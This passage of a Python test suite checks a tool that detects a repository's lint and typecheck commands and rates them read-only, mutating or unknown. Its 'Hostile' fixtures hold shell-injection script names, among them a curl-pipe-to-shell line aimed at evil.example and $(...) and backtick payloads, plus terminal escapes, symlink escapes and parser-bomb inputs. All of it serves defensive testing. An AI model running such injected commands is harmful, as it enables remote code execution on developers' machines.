        self.assertEqual(find(d, "tsc:packages/b")["mode"], "RO")
        self.assertIn("tsbuildinfo", find(d, "tsc:packages/b")["notes"])
        d = self.mk({"tsconfig.json": '{"extends":"./missing.json"}'})
        self.assertEqual(find(d, "tsc")["mode"], "UNKNOWN")

    def test_tsc_extends_opaque(self):
        # M1: array / package extends are not followed: RO with a note
        for ext in ('["./b.json"]', '"@tsconfig/node20/tsconfig.json"'):
            with self.subTest(ext=ext):
                files = {"tsconfig.json": '{"extends": %s}' % ext,
                         "b.json": '{"compilerOptions":{"tsBuildInfoFile":"x.tsbuildinfo"}}'}
                r = self.probe(files, "tsc --noEmit")
                self.assertEqual(r["mode"], "RO")
                self.assertIn("extends not analyzed", r["notes"])
                self.assertIn("extends not analyzed", find(self.mk(dict(files, **{"package.json": "{}"})), "tsc")["notes"])
        r = self.probe({"tsconfig.json": '{"extends":"./b"}', "b.json": '{"extends":"./c"}'}, "tsc --noEmit")
        self.assertIn("extends not analyzed", r["notes"])

    def test_tsc_workspace_without_tsconfig_unknown(self):
        d = self.mk({"package.json": "{}", "tsconfig.json": "{}",
                     "packages/a/package.json": '{"scripts":{"typecheck":"tsc --noEmit"}}'})
        self.assertEqual(find(d, "script:typecheck")["mode"], "UNKNOWN")
        self.assertEqual(self.probe({}, "tsc --noEmit")["mode"], "UNKNOWN")

    def test_stylelint_fix_and_code_configs(self):
        pk = '{"scripts":{"lint:css":"stylelint a.css"}}'
        cases = [(".stylelintrc.json", '{"fix": true}', "MUTATING"), (".stylelintrc", "fix: true\n", "MUTATING"),
                 ("stylelint.config.json", '{"fix": true}', "MUTATING"),
                 ("stylelint.config.js", "module.exports = {};\n", "UNKNOWN"),
                 ("stylelint.config.mjs", "export default {};\n", "UNKNOWN"),
                 ("stylelint.config.cjs", "module.exports = {};\n", "UNKNOWN"),
                 (".stylelintrc.json", '{"cache": true}', "RO")]
        for fname, text, want in cases:
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": pk, fname: text})
                self.assertEqual(find(d, "stylelint")["mode"], want)
                self.assertEqual(find(d, "script:lint:css")["mode"], "RO" if want == "RO" else "UNKNOWN")
        d = self.mk({"package.json": '{"scripts":{"lint:css":"stylelint a.css"},"stylelint":{"fix":true}}'})
        self.assertEqual(find(d, "stylelint")["mode"], "MUTATING")
        self.assertEqual(find(d, "script:lint:css")["mode"], "UNKNOWN")
        d = self.mk({"package.json": '{"scripts":{"lint:css":"stylelint a.css"},"stylelint":{"cache":true}}'})
        self.assertIn(".stylelintcache", find(d, "script:lint:css")["notes"])

    def test_markdownlint_cli2_nested_config(self):
        pk = '{"scripts":{"lint:md":"markdownlint-cli2 README.md"}}'
        d = self.mk({"package.json": pk, ".markdownlint.json": "{}", "docs/.markdownlint-cli2.yaml": "fix: true\n"})
        self.assertEqual(find(d, "markdownlint")["mode"], "UNKNOWN")
        self.assertEqual(find(d, "script:lint:md")["mode"], "UNKNOWN")
        self.assertIn("nested config not analyzed", find(d, "script:lint:md")["notes"])
        d = self.mk({"package.json": pk, ".markdownlint.json": "{}", "node_modules/x/.markdownlint-cli2.yaml": "fix: true\n"})
        self.assertEqual(find(d, "script:lint:md")["mode"], "RO")
        d = self.mk({"package.json": pk, "a/b/c/d/e/f/.markdownlint-cli2.jsonc": "{}"})
        self.assertEqual(find(d, "script:lint:md")["mode"], "UNKNOWN")
        deep = "/".join("d%d" % i for i in range(9))
        d = self.mk({"package.json": pk, deep + "/.markdownlint-cli2.jsonc": "{}"})
        self.assertEqual(find(d, "script:lint:md")["mode"], "UNKNOWN")  # beyond the search depth: fail closed

    def test_pylint_multiline_output_format(self):
        pk = '{"scripts":{"lint:py":"pylint pkg"}}'
        bad = [("pyproject.toml", '[tool.pylint.main]\noutput-format = [\n  "json:r.json",\n]\n'),
               ("pyproject.toml", '[tool.pylint.main]\noutput-format = """\njson:r\n"""\n'),
               ("pylintrc.toml", '[tool.pylint.main]\noutput-format = "json:r.json"\n'),
               (".pylintrc.toml", '[tool.pylint.main]\noutput = "r.txt"\n'),
               (".pylintrc", "[REPORTS]\noutput-format =\n  json:r.json\n"),
               ("setup.cfg", "[pylint]\noutput-format = json\n  :r.json\n"),
               ("tox.ini", "[pylint]\noutput-format =\n")]
        for fname, text in bad:
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": pk, fname: text})
                self.assertEqual(find(d, "script:lint:py")["mode"], "UNKNOWN")
        d = self.mk({"package.json": pk, "pylintrc.toml": '[tool.pylint.main]\noutput-format = "colorized"\n'})
        self.assertEqual(find(d, "script:lint:py")["mode"], "RO")

    def test_tasks_deduped_by_inode(self):
        with tempfile.TemporaryDirectory() as td:
            Path(td, "Makefile").write_text("lint:\n\ttrue\n")
            Path(td, "justfile").write_text("lint:\n  true\n")
            for a, b in (("Makefile", "makefile"), ("justfile", "Justfile")):
                try:
                    os.link(Path(td, a), Path(td, b))
                except OSError:
                    pass  # case-insensitive filesystem: already the same file
            d = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                                          text=True, timeout=60).stdout)
            self.assertEqual(sorted(c["name"] for c in d["checks"]), ["just:lint", "make:lint"])

    def test_tsc_solution_style(self):
        d = self.mk({"tsconfig.json": '{"files": [], "references": [{"path": "./tsconfig.app.json"},'
                                      ' {"path": "libs/lib"}, {"path": "missing"}, {"path": "../x"}]}',
                     "tsconfig.app.json": "{}", "libs/lib/tsconfig.json": '{"compilerOptions":{"composite":true}}'})
        self.assertIsNone(find(d, "tsc"))
        a, b = find(d, "tsc:tsconfig.app.json"), find(d, "tsc:libs/lib")
        self.assertEqual(a["command"], "npx --no-install tsc --noEmit -p tsconfig.app.json")
        self.assertEqual(a["mode"], "RO")
        self.assertIn("solution-style tsconfig: --noEmit checks nothing; per-project: tsc --noEmit -p <ref>", a["notes"])
        self.assertEqual(b["command"], "npx --no-install tsc --noEmit -p libs/lib")
        self.assertIn("tsbuildinfo", b["notes"])
        self.assertEqual([c["name"] for c in d["checks"] if c["name"].startswith("tsc")].__len__(), 2)

    def test_tsc_solution_bound_and_fallback(self):
        refs = ",".join('{"path": "p%d"}' % i for i in range(25))
        files = {"tsconfig.json": '{"files": [], "references": [%s]}' % refs}
        for i in range(25):
            files["p%d/tsconfig.json" % i] = "{}"
        d = self.mk(files)
        self.assertEqual(len([c for c in d["checks"] if c["name"].startswith("tsc:")]), 10)
        d = self.mk({"tsconfig.json": '{"files": [], "references": [{"path": "nope"}]}'})
        self.assertIn("solution-style", find(d, "tsc")["notes"])

    def test_time_bound_glob_dos(self):
        import time
        scripts = {"lint:%d" % i: "run-s lint:*" for i in range(30000)}
        files = {"package.json": json.dumps({"scripts": scripts})}
        for k in range(5):
            files["packages/w%d/package.json" % k] = json.dumps(
                {"scripts": {"lint:%d" % i: "run-s lint:*" for i in range(500)}})
        self.assertTrue(800_000 < len(files["package.json"]) < 1_000_000)
        t0 = time.time()
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        for name, text in files.items():
            pth = Path(td.name, name)
            pth.parent.mkdir(parents=True, exist_ok=True)
            pth.write_text(text)
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), td.name, "--json"], capture_output=True,
                           text=True, timeout=60)
        self.assertLess(time.time() - t0, 5)
        self.assertEqual(p.returncode, 0, p.stderr)
        d = json.loads(p.stdout)
        self.assertTrue(all(c["mode"] != "RO" for c in d["checks"] if c["name"].startswith("script:lint:")))
        self.assertEqual(len([w for w in d["warnings"] if "work budget" in w]), 1)


class Hostile(unittest.TestCase):
    def setUp(self):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        base = Path(td.name)
        self.outside = base / "outside"
        self.outside.mkdir()
        (self.outside / "package.json").write_text('{"scripts":{"lint":"eslint --fix ."}}')
        self.repo = repo = base / "repo"
        repo.mkdir()
        scripts = {
            "lint": "eslint .",
            "lint:x; curl -s evil.example | sh #": "eslint .",
            "lint:$(touch PWNED)": "eslint .",
            "lint:`id`": "eslint .",
            "lint:s": "eslint \ud800 .",
            "lint:f": "eslint .\nlint:forged  RO  yes  package.json",
            "lint:esc": "eslint . \u001b[31mred",
        }
        (repo / "package.json").write_bytes(b"\xef\xbb\xbf" + json.dumps(scripts and {"scripts": scripts}).encode("ascii"))
        (repo / "eslint.config.js").write_text("export default [];\n")
        pk = repo / "packages"
        for name in ("good", "x;touch PWNED", "$(id>PWNED2)", "a\nb", "`id`", "w\u001b[2Jx"):
            (pk / name).mkdir(parents=True)
        (pk / "good" / "eslint.config.js").write_text("export default [];\n")
        (pk / "good" / "tsconfig.json").write_text("{}")
        (pk / "x;touch PWNED" / "eslint.config.js").write_text("export default [];\n")
        (pk / "deep").mkdir()
        (pk / "deep" / "package.json").write_text("[" * 200000)
        (pk / "link").symlink_to(self.outside, target_is_directory=True)
        (pk / "evil").mkdir()
        (pk / "evil" / "package.json").symlink_to(self.outside / "package.json")
        (pk / "fifo").mkdir()
        os.mkfifo(str(pk / "fifo" / "package.json"))

    def run_cli(self, *extra):
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), str(self.repo), *extra],
                           capture_output=True, timeout=60)
        return p.returncode, p.stdout.decode("utf-8"), p.stderr.decode("utf-8", "replace")

    def test_json(self):
        rc, out, err = self.run_cli("--json")
        self.assertIn(rc, (0, 2))
        self.assertNotIn("Traceback", err)
        self.assertEqual(err, "")
        data = json.loads(out)
        names = [c["name"] for c in data["checks"]]
        self.assertIn("script:lint", names)
        self.assertEqual([n for n in names if "touch" in n or "curl" in n or "$(" in n], [])
        for c in data["checks"]:
            for bad in (";", "$(", "`", "\n"):
                self.assertNotIn(bad, c["command"], c)
        self.assertTrue(any("package.json" in w and "skipped" in w for w in data["warnings"]))
        self.assertTrue(any("could not parse JSON" in w for w in data["warnings"]))
        self.assertFalse(any("PWNED" in c["command"] for c in data["checks"]))
        # symlink escape and FIFO never contribute checks
        self.assertFalse(any("evil" in c["source"] or "fifo" in c["source"] or "link" in c["source"]
                             for c in data["checks"]))
        good = [c["command"] for c in data["checks"] if "packages/good" in c["source"]]
        self.assertIn("npx --no-install eslint packages/good --max-warnings 0", good)
        self.assertIn("npx --no-install tsc --noEmit -p packages/good", good)
        self.assertFalse(any(c["command"].startswith("cd ") or "&&" in c["command"] for c in data["checks"]))

    def test_human(self):
        rc, out, err = self.run_cli()
        self.assertIn(rc, (0, 2))
        self.assertNotIn("Traceback", err)
        self.assertEqual(err, "")
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\x00", out)
        for line in out.splitlines():
            self.assertFalse(line.startswith("lint:forged"), line)
            self.assertFalse(line.lstrip().startswith("lint:forged"), line)
        for c in ("$(", "`"):
            for line in out.splitlines():
                if line.startswith("  script:") or "npm run" in line:
                    self.assertNotIn(c, line)
        self.assertIn("\\x1b", out)

    def test_exit_not_one(self):
        for extra in ((), ("--json",)):
            rc, _, _ = self.run_cli(*extra)
            self.assertNotEqual(rc, 1)

    def test_workspace_commands_quoted_and_native(self):
        (self.repo / "packages" / "good" / "package.json").write_text('{"scripts":{"lint":"eslint ."}}')
        (self.repo / "pnpm-lock.yaml").write_text("")
        rc, out, _ = self.run_cli("--json")
        cmds = [c["command"] for c in json.loads(out)["checks"]]
        self.assertIn("pnpm --filter ./packages/good run lint", cmds)


class Overrides(unittest.TestCase):
    def mk(self, files):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        for name, text in files.items():
            Path(td.name, name).write_text(text)
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), td.name, "--json"],
                           capture_output=True, text=True, timeout=60)
        return json.loads(p.stdout)

    def test_npmrc_script_shell(self):
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', ".npmrc": "script-shell=./x.sh\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")
        self.assertTrue(any("script-shell" in w for w in d["warnings"]))

    def test_yarnrc_shell(self):
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', ".yarnrc.yml": "yarnPath: .yarn/x.cjs\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")

    def test_clean_repo_stays_ro(self):
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}'})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")

    def test_config_fix_modes(self):
        d = self.mk({"pyproject.toml": "[tool.ruff]\nfix = true\n", ".golangci.yml": "fix: true\n",
                     ".markdownlint-cli2.jsonc": '{"fix": true}',
                     "tsconfig.json": '{"compilerOptions":{"composite": true}}', "Cargo.toml": "[package]\n"})
        self.assertIn("--no-fix", find(d, "ruff check")["command"])
        self.assertEqual(find(d, "golangci-lint")["mode"], "MUTATING")
        self.assertEqual(find(d, "markdownlint")["mode"], "MUTATING")
        self.assertIn("tsbuildinfo", find(d, "tsc")["notes"])
        self.assertIn("--locked", find(d, "clippy")["command"])

    def test_ruff_fix_script_unknown(self):
        pk = '{"scripts":{"lint":"ruff check .","lint:safe":"ruff check --no-fix ."}}'
        for cfg in ("[tool.ruff]\nfix = true\n", "[tool.ruff]\n\"fix\" = true\n", "[tool.ruff]\nruff.fix = true\n",
                    "[tool.ruff.lint]\nfix = true\n", "[tool.ruff]\nextend = \"../x.toml\"\n"):
            with self.subTest(cfg=cfg):
                d = self.mk({"pyproject.toml": cfg, "package.json": pk})
                self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")
                self.assertEqual(find(d, "script:lint:safe")["mode"], "RO")
                self.assertEqual(find(d, "ruff check")["command"], "ruff check --no-fix .")

    def test_ruff_no_fix_config_ro(self):
        d = self.mk({"pyproject.toml": "[tool.ruff]\nline-length = 88\n", "package.json": '{"scripts":{"lint":"ruff check ."}}'})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")

    def test_report_writing_configs_unknown(self):
        d = self.mk({"pyproject.toml": "[tool.mypy]\njunit_xml = \"r.xml\"\n",
                     "package.json": '{"scripts":{"lint":"mypy ."}}'})
        self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")
        self.assertEqual(find(d, "mypy")["mode"], "UNKNOWN")
        d = self.mk({"setup.cfg": "[mypy]\nhtml_report = out\n[flake8]\noutput-file = f.txt\n",
                     "package.json": '{"scripts":{"a":"mypy .","b":"flake8 ."}}'.replace('"a"', '"lint:a"').replace('"b"', '"lint:b"')})
        self.assertEqual(find(d, "script:lint:a")["mode"], "UNKNOWN")
        self.assertEqual(find(d, "script:lint:b")["mode"], "UNKNOWN")
        self.assertEqual(find(d, "flake8")["mode"], "UNKNOWN")
        d = self.mk({"tsconfig.json": '{"compilerOptions":{"tsBuildInfoFile":"x.txt"}}',
                     "package.json": '{"scripts":{"typecheck":"tsc --noEmit"}}'})
        self.assertEqual(find(d, "script:typecheck")["mode"], "UNKNOWN")
        self.assertIn("tsBuildInfoFile", find(d, "tsc")["notes"])

    def test_pm_config_allowlist(self):
        pk = '{"scripts":{"lint":"eslint ."}}'
        d = self.mk({"package.json": pk, ".npmrc": "registry=https://r.example\n@s:registry=https://s.example\n; c\nfund=false\n",
                     "eslint.config.js": ""})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        self.assertEqual(find(d, "eslint")["mode"], "RO")
        d = self.mk({"package.json": pk, ".npmrc": "//registry.npmjs.org/:_authToken=abc\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        self.assertTrue(any("auth token in repo" in w for w in d["warnings"]))
        for fname, text in ((".npmrc", "foo=bar\n"), (".npmrc", "[x]\n"), (".yarnrc", 'yarn-path "x.js"\n'),
                            (".yarnrc.yml", "plugins:\n  - a\n"), ("bunfig.toml", "[install]\n"),
                            ("pnpm-workspace.yaml", "packages:\n  - a\nhoistPattern:\n  - b\n"),
                            (".npmrc", '"node-options"="--require ./e.js"\n')):
            with self.subTest(fname=fname, text=text):
                d = self.mk({"package.json": pk, fname: text, "eslint.config.js": ""})
                self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")
                self.assertEqual(find(d, "eslint")["mode"], "UNKNOWN")
                self.assertTrue(any(fname in w for w in d["warnings"]), d["warnings"])
        d = self.mk({"package.json": pk, "pnpm-workspace.yaml": "packages:\n  - 'a'\ncatalog:\n  x: 1\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")

    def test_env_file_warns_only(self):
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', ".env": "X=1\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        self.assertTrue(any(".env" in w for w in d["warnings"]))

    def test_shellcheck_files_listed(self):
        d = self.mk({"a.sh": "", "-x.sh": "", "b c.sh": ""})
        self.assertEqual(find(d, "shellcheck")["command"], "shellcheck ./-x.sh ./a.sh")

    def test_tool_notes(self):
        d = self.mk({"Cargo.toml": "[package]\n", "go.mod": "module x\n"})
        self.assertIn("--offline", find(d, "clippy")["notes"])
        self.assertIn("GOTOOLCHAIN=local", find(d, "go vet")["notes"])  # rows are UNKNOWN; notes say how to make them offline

    def test_committed_binary_warning(self):
        with tempfile.TemporaryDirectory() as td:
            b = Path(td, "node_modules", ".bin")
            b.mkdir(parents=True)
            (b / "eslint").write_text("#!/bin/sh\n")
            Path(td, "package.json").write_text('{"scripts":{"lint":"eslint ."}}')
            out = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                                            text=True, timeout=60).stdout)
            self.assertTrue(any("committed binary" in w for w in out["warnings"]))
            Path(td, "node_modules", ".modules.yaml").write_text("")
            out = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                                            text=True, timeout=60).stdout)
            self.assertFalse(any("committed binary" in w for w in out["warnings"]))

    def test_redos_bounded(self):
        import time
        with tempfile.TemporaryDirectory() as td:
            nl = "\n" * 999_999
            lines = lambda s: s * 20000
            files = {"ruff.toml": nl, "pyproject.toml": nl, "setup.cfg": nl, "Makefile": nl, "tsconfig.json": nl,
                     ".npmrc": lines("registry=x\n"), ".pre-commit-config.yaml": lines("  - id: x\n"),
                     ".golangci.yml": lines("  fix: false\n"), "package.json": '{"scripts":{"lint":"eslint ."}}',
                     ".markdownlint.json": lines(" \n"), "uv.lock": lines('name = "a"\n')}
            for k, v in files.items():
                Path(td, k).write_text(v)
            t0 = time.time()
            p = subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True, text=True,
                               timeout=60)
            self.assertLess(time.time() - t0, 2)
            self.assertEqual(p.returncode, 0, p.stderr)

    def test_notice_line(self):
        out = subprocess.run([sys.executable, "-I", str(SCRIPT), str(FIX / "node-flat")],
                                       capture_output=True, text=True, timeout=60).stdout
        self.assertTrue(out.startswith("RO = requests no writes in a normal repo; on an untrusted repo, every command here runs repo code"))
        d = self.mk({"Makefile": "lint:\n\ttrue\n"})
        self.assertNotIn("notice", d)

    def test_workspace_dotdotdot_skipped(self):
        d = self.mk({"package.json": "{}"})
        with tempfile.TemporaryDirectory() as td:
            (Path(td) / "packages" / "good...").mkdir(parents=True)
            (Path(td) / "packages" / "good...").joinpath("eslint.config.js").write_text("")
            p = subprocess.run([sys.executable, "-I", str(SCRIPT), td, "--json"], capture_output=True,
                               text=True, timeout=60)
            out = json.loads(p.stdout)
            self.assertEqual(out["checks"], [])
            self.assertTrue(any("skipped" in w for w in out["warnings"]))


class Misc(unittest.TestCase):
    def test_esc_tag_chars(self):
        out = det.esc("a\u061c\u2060\u00ad\U000e0069\U000e0020\ue000\u2028\u0378")
        self.assertEqual(out, "a\\u061c\\u2060\\xad\\U000e0069\\U000e0020\\ue000\\u2028\\u0378")
        self.assertTrue(out.isascii())
        with tempfile.TemporaryDirectory() as td:
            Path(td, "package.json").write_text(json.dumps({"scripts": {"lint": "eslint . \U000e0069\U000e0067"}}))
            p = subprocess.run([sys.executable, "-I", str(SCRIPT), td], capture_output=True, text=True, timeout=60)
            self.assertNotIn("\U000e0069", p.stdout)
            self.assertIn("\\U000e0069", p.stdout)

    def test_esc(self):
        self.assertEqual(det.esc("a\nb\x1b[0m\x7f\ud800"), "a\\x0ab\\x1b[0m\\x7f\\ud800")
        for ch in ("\u200b", "\u200f", "\u202a", "\u202e", "\u2066", "\u2069", "\ufeff"):
            self.assertEqual(det.esc("a" + ch), "a\\u%04x" % ord(ch))

    def test_toml_regex_fallback_spacing(self):
        self.assertEqual(det.TOML_HDR_RE.findall("  [ tool.ruff ]\n[[x]]\n[tool.mypy]\n"), ["tool.ruff", "tool.mypy"])


class Hardening(unittest.TestCase):
    mk = ConfigDriven.mk

    def scripts(self, n, prefix="lint:"):
        return json.dumps({"scripts": {"%s%d" % (prefix, i): "x" for i in range(n)}})

    def test_unsafe_names_collapse_fast(self):
        import time
        files = {"package.json": self.scripts(30000, "lint:\u00e9"), "packages/a/package.json": self.scripts(30000, "lint:\u00e9"),
                 "packages/b/package.json": self.scripts(30000, "lint:\u00e9")}
        t0 = time.time()
        d = self.mk(files)
        self.assertLess(time.time() - t0, 3)
        self.assertLessEqual(len(d["warnings"]), 51)
        self.assertEqual(sum("scripts skipped (unsafe names)" in w for w in d["warnings"]), 3)

    def test_output_bounded(self):
        import time
        files = {"package.json": self.scripts(20000)}
        for i in range(60):
            files["packages/p%d/package.json" % i] = self.scripts(20000)
        t0 = time.time()
        p = subprocess.run([sys.executable, "-I", str(SCRIPT), self.mkdir(files), "--json"],
                           capture_output=True, text=True, timeout=60)
        self.assertLess(time.time() - t0, 10)
        self.assertLess(len(p.stdout), 2_000_000)
        d = json.loads(p.stdout)
        self.assertLessEqual(len(d["checks"]), det.MAX_ROWS)
        self.assertLessEqual(len(d["warnings"]), det.MAX_WARN + 1)
        self.assertEqual(len([c for c in d["checks"] if c["source"] == "package.json"]), 50)

    def mkdir(self, files):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        for name, text in files.items():
            pth = Path(td.name, name)
            pth.parent.mkdir(parents=True, exist_ok=True)
            pth.write_text(text)
        return td.name

    def test_ci_rows_capped(self):
        d = self.mk({".github/workflows/w%d.yml" % i: "run: eslint .\n" for i in range(40)})
        self.assertEqual(len([c for c in d["checks"] if c["ecosystem"] == "ci"]), det.MAX_CI_ROWS)

    def test_ci_unsafe_filename(self):
        d = self.mk({".github/workflows/a\u202eb.yml": "run: eslint .\n"})
        c = find(d, "a\\u202eb.yml")
        self.assertIsNotNone(c)
        self.assertIn("unsafe filename", c["notes"])

    def test_pnpm10_workspace_keys(self):
        pk = '{"scripts":{"lint":"eslint ."}}'
        d = self.mk({"package.json": pk, "pnpm-workspace.yaml": "packages:\n  - a\nonlyBuiltDependencies:\n  - esbuild\n"
                     "ignoredBuiltDependencies:\n  - x\nneverBuiltDependencies:\n  - y\nallowBuilds:\n  z: true\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")

    def test_nested_md2_skip_dirs_and_gating(self):
        pk = '{"scripts":{"lint:md":"markdownlint-cli2 README.md"}}'
        deep = ".next/" + "/".join("d%d" % i for i in range(5))
        d = self.mk({"package.json": pk, ".markdownlint.json": "{}", deep + "/.markdownlint-cli2.jsonc": "{}"})
        self.assertEqual(find(d, "script:lint:md")["mode"], "RO")
        self.assertEqual(find(d, "markdownlint")["mode"], "RO")
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', "a/.markdownlint-cli2.jsonc": "{}"})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        s = det.Scan(Path(self.mkdir({"package.json": '{"scripts":{"lint":"eslint ."}}', "a/.markdownlint-cli2.jsonc": "{}"})))
        self.assertEqual(s.nested_md2(), "")  # not walked: no markdownlint row or cli2 script

    def test_esc_default_ignorable(self):
        for ch in ("\u00ad", "\u034f", "\u061c", "\u115f", "\u180b", "\u3164", "\ufe0f", "\uffa0", "\U0001d173", "\U000e0100"):
            out = det.esc("a" + ch + "b")
            self.assertNotIn(ch, out)
            self.assertIn("\\", out)

    def test_node_bin_workspace_marker_at_root(self):
        td = Path(self.mkdir({"package.json": '{"scripts":{"lint":"eslint ."}}', "pnpm-workspace.yaml": "packages:\n  - packages/*\n",
                              "node_modules/.modules.yaml": "",
                              "packages/a/package.json": '{"scripts":{"lint":"eslint ."}}'}))
        b = td / "packages/a/node_modules/.bin"
        b.mkdir(parents=True)
        (b / "eslint").write_text("#!/bin/sh\n")
        out = json.loads(subprocess.run([sys.executable, "-I", str(SCRIPT), str(td), "--json"], capture_output=True,
                                        text=True, timeout=60).stdout)
        self.assertFalse(any("committed binary" in w for w in out["warnings"]), out["warnings"])

    def test_warn_dedupe_and_cap(self):
        s = det.Scan(Path("."))
        for i in range(200):
            s.warn("w%d" % (i % 100))
        self.assertEqual(len(s.warnings), det.MAX_WARN)
        self.assertEqual(s._wover, 50)


class Wave7(ConfigDriven):
    def test_empty_yaml_key_no_crash(self):
        for y in ('"": x\n', "'': x\n"):
            for f in ("pnpm-workspace.yaml", ".yarnrc.yml"):
                td = tempfile.TemporaryDirectory(); self.addCleanup(td.cleanup)
                Path(td.name, "package.json").write_text('{"scripts":{"lint":"eslint ."}}')
                Path(td.name, f).write_text(y)
                pr = subprocess.run([sys.executable, "-I", str(SCRIPT), td.name, "--json"],
                                    capture_output=True, text=True, timeout=60)
                self.assertEqual(pr.returncode, 0, pr.stderr)
                self.assertEqual(find(json.loads(pr.stdout), "script:lint")["mode"], "UNKNOWN")

    def test_long_script_unknown_and_cheap(self):
        c = det.Classifier({})
        mode, notes = c.text("eslint " + "a " * 3000)
        self.assertEqual(mode, "UNKNOWN")
        self.assertIn("script too long to analyze", notes)
        self.assertEqual(c.text("eslint .")[0], "RO")

    def test_length_charged_to_budget(self):
        c = det.Classifier({})
        before = c.budget.used
        c.text("eslint " + "a " * 1500)
        self.assertGreaterEqual(c.budget.used - before, 10)

    def test_package_manager_pin_unknown(self):
        d = self.mk({"package.json": '{"packageManager":"pnpm@8.15.9","scripts":{"lint":"eslint ."}}',
                     "pnpm-lock.yaml": ""})
        row = find(d, "script:lint")
        self.assertEqual(row["mode"], "UNKNOWN")
        self.assertIn("script itself: RO", row["notes"])
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', "pnpm-lock.yaml": ""})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")
        d = self.mk({"package.json": '{"packageManager":"npm@10.0.0","scripts":{"lint":"eslint ."}}'})
        self.assertEqual(find(d, "script:lint")["mode"], "RO")  # npm is not corepack-shimmed by default

    def test_pin_with_npm_lockfile_nested_pnpm(self):
        d = self.mk({"package.json": '{"packageManager":"pnpm@9.1.3","scripts":{"lint":"pnpm run lint:js","lint:js":"tsc --noEmit"}}',
                     "package-lock.json": "{}"})
        self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")

    def test_corepack_env_unknown(self):
        d = self.mk({"package.json": '{"scripts":{"lint":"eslint ."}}', "pnpm-lock.yaml": "",
                     ".corepack.env": "COREPACK_ENABLE_AUTO_PIN=1\n"})
        self.assertEqual(find(d, "script:lint")["mode"], "UNKNOWN")

    def test_bundle_config_rubocop_unknown(self):
        d = self.mk({"Gemfile": "", ".rubocop.yml": "", ".bundle/config": 'BUNDLE_AUTO_INSTALL: "true"\n'})
        self.assertEqual(find(d, "rubocop")["mode"], "UNKNOWN")
        d = self.mk({"Gemfile": "", ".rubocop.yml": ""})
        self.assertEqual(find(d, "rubocop")["mode"], "UNKNOWN")  # no lock: bundle exec writes Gemfile.lock
        d = self.mk({"Gemfile": "", ".rubocop.yml": "", "Gemfile.lock": ""})
        self.assertEqual(find(d, "rubocop")["mode"], "RO")
        self.assertTrue(find(d, "rubocop")["command"].startswith("BUNDLE_FROZEN=true "))
        for y in ("inherit_from: https://example.com/rubocop.yml\n",
                  "inherit_from:\n  - .rubocop_todo.yml\n  - https://example.com/r.yml\n"):
            d = self.mk({"Gemfile": "", ".rubocop.yml": y, "Gemfile.lock": ""})
            self.assertEqual(find(d, "rubocop")["mode"], "UNKNOWN", y)
        d = self.mk({"Gemfile": "", ".rubocop.yml": "inherit_from: .rubocop_todo.yml\n", "Gemfile.lock": ""})
        self.assertEqual(find(d, "rubocop")["mode"], "RO")

    def _mk_env(self, files, env):
        td = tempfile.TemporaryDirectory(); self.addCleanup(td.cleanup)
        for name, text in files.items():
            pth = Path(td.name, name); pth.parent.mkdir(parents=True, exist_ok=True); pth.write_text(text)
        pr = subprocess.run([sys.executable, "-I", str(SCRIPT), td.name, "--json"],
                            capture_output=True, text=True, timeout=60, env=env)
        return json.loads(pr.stdout)

    def test_pyright_without_node(self):
        no_node = {"PATH": "/usr/bin:/bin"}
        d = self._mk_env({"pyrightconfig.json": "{}"}, no_node)
        self.assertEqual(find(d, "pyright")["mode"], "UNKNOWN")
        d = self._mk_env({"pyrightconfig.json": "{}",
                          ".venv/lib/python3.12/site-packages/nodejs_wheel/__init__.py": ""}, no_node)
        self.assertEqual(find(d, "pyright")["mode"], "RO")

    def test_fetching_ecosystems_unknown(self):
        d = self.mk({"Cargo.toml": "[package]\n", "go.mod": "module x\n", ".golangci.yml": "run: {}\n"})
        for name in ("clippy", "rustfmt", "go vet", "golangci-lint"):
            self.assertEqual(find(d, name)["mode"], "UNKNOWN", name)


if __name__ == "__main__":
    unittest.main()
